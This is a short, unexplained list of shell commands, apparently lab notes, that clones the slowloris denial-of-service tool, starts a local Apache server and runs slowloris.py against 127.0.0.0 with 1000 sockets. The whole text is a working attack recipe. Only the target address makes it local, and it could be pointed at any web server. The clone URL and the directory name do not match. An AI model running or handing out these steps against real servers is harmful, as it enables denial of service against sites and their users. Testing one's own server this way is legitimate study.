git clone https://github.com/gkbrk/slowloris.net

sudo apt install python3

service apache2 start

service apache2 status

127.0.0.0

cd slowloris

python3 slowloris.py 127.0.0.0 -s 1000
